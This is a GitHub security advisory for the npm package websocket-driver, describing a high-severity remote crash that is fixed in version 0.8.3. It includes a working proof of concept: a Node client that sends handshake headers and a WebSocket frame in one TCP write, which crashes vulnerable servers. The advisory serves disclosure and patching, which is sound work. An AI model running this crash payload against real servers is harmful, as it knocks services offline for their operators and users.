---
id: "ghsa-mxfr-rg9v-vp3c"
title: "GHSA-mxfr-rg9v-vp3c: websocket-driver: Server crash triggered by client sending message data in the same TCP chunk as request headers"
aliases:
  - "GHSA-mxfr-rg9v-vp3c"
  - "CVE-2026-144303"
order: 79738795
ghsa:
  id: "GHSA-mxfr-rg9v-vp3c"
  severity: "HIGH"
  published: "2026-12-04T21:54:48Z"
  modified: "2026-12-04T21:54:48Z"
  ecosystems:
    - "npm"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-248"
---

# GHSA-mxfr-rg9v-vp3c: websocket-driver: Server crash triggered by client sending message data in the same TCP chunk as request headers

| Field | Value |
| --- | --- |
| Advisory | GHSA-mxfr-rg9v-vp3c |
| Aliases | CVE-2026-144303 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html) |
| Published | 2026-12-04T21:54:48Z |
| Modified | 2026-12-04T21:54:48Z |
| Reviewed by GitHub | 2026-12-04T21:54:48Z |
| Published by NVD | 2026-12-03T18:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | websocket-driver | introduced 0, fixed 0.8.3 |  |

## Details

##### Summary

A WebSocket server implemented using `websocket-driver` can be made to crash by a remote client sending WebSocket message data in the TCP chunk as its handshake request headers.

##### Details

The `websocket.http()` driver constructor is designed to be used with the Node HTTP `upgrade` event, which yields an HTTP request, the bare TCP socket, and a buffer containing the request body to the event listener. The documentation instructs users to pass the request body to the driver, before calling `start()` on it, like so:

```js
server.on('upgrade', (request, socket, body) => {
  if (!websocket.isWebSocket(request)) return
  let driver = websocket.http(request)
  driver.io.write(body)
  // set up event listeners...
  driver.start()
})
```

This API was originally designed to deal with the Draft 76 handshake, which included an 8-byte body as part of the handshake data. When this version is in use, the driver handles this sequence of calls correctly.

When the RFC 6455 standard protocol is in use, `body` should typically be empty, since clients should not send messages before the handshake completes. However, if `body` is not empty, then passing it to `driver.io.write()` before calling `driver.start()` triggers an exception due to the parser not being initialised. This exception crashes the process.

This has been mitigated by buffering this input and parsing it when `start()` is called, so that any data received before `start()` is called is not lost. This buffering is subject to the `maxLength` configuration parameter so clients cannot abuse this to grow the server's buffer indefinitely.

##### Proof of concept

Given a server set up as follows:

```js
const http = require('http')
const websocket = require('websocket-driver')

let server = http.createServer()

server.on('upgrade', (request, socket, body) => {
  if (!websocket.isWebSocket(request)) return

  let driver = websocket.http(request)

  driver.io.write(body)
  socket.pipe(driver.io).pipe(socket)

  driver.messages.on('data', (m) => console.log({ m }))

  driver.start()
})

server.listen(5077, '127.0.0.1')
```

The following client opens a connection and constructs a buffer containing WebSocket handshake headers immediately followed by a WebSocket message. It writes this buffer to the socket as a single chunk.

```js
const net = require('net')

let socket = net.connect(5077, '127.0.0.1')

let httpMessage = Buffer.from(
  'GET / HTTP/1.1\r\n' +
  'Host: 127.0.0.1\r\n' +
  'Connection: Upgrade\r\n' +
  'Upgrade: websocket\r\n' +
  `Sec-WebSocket-Key: ${btoa('the sample nonce')}\r\n` +
  'Sec-WebSocket-Version: 13\r\n' +
  '\r\n'
)

// FIN = 1, mask key 00 00 00 00, payload 'a'
let maskedTextFrame = Buffer.from([0x81, 0x81, 0, 0, 0, 0, 0x61])

// the frame is sent in the same write as the handshake,
// so it arrives in the `body` (head) argument of the 'upgrade' event
socket.write(Buffer.concat([httpMessage, maskedTextFrame]))
socket.on('error', () => {})
```

On receiving this chunk, the server immediately crashes. After patching, the server prints the message the client sent.

##### Impact

An unauthenticated remote client can crash any Node.js process that follows the README's "Server-side with HTTP" example, with a single TCP write.

## References

- WEB: <https://github.com/faye/websocket-driver-node/security/advisories/GHSA-mxfr-rg9v-vp3c>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144303>
- WEB: <https://github.com/faye/websocket-driver-node/commit/66486511c8b90ce6de4ea5b613109562f4cb5900>
- PACKAGE: <https://github.com/faye/websocket-driver-node>
- WEB: <https://github.com/faye/websocket-driver-node/releases/tag/0.8.3>
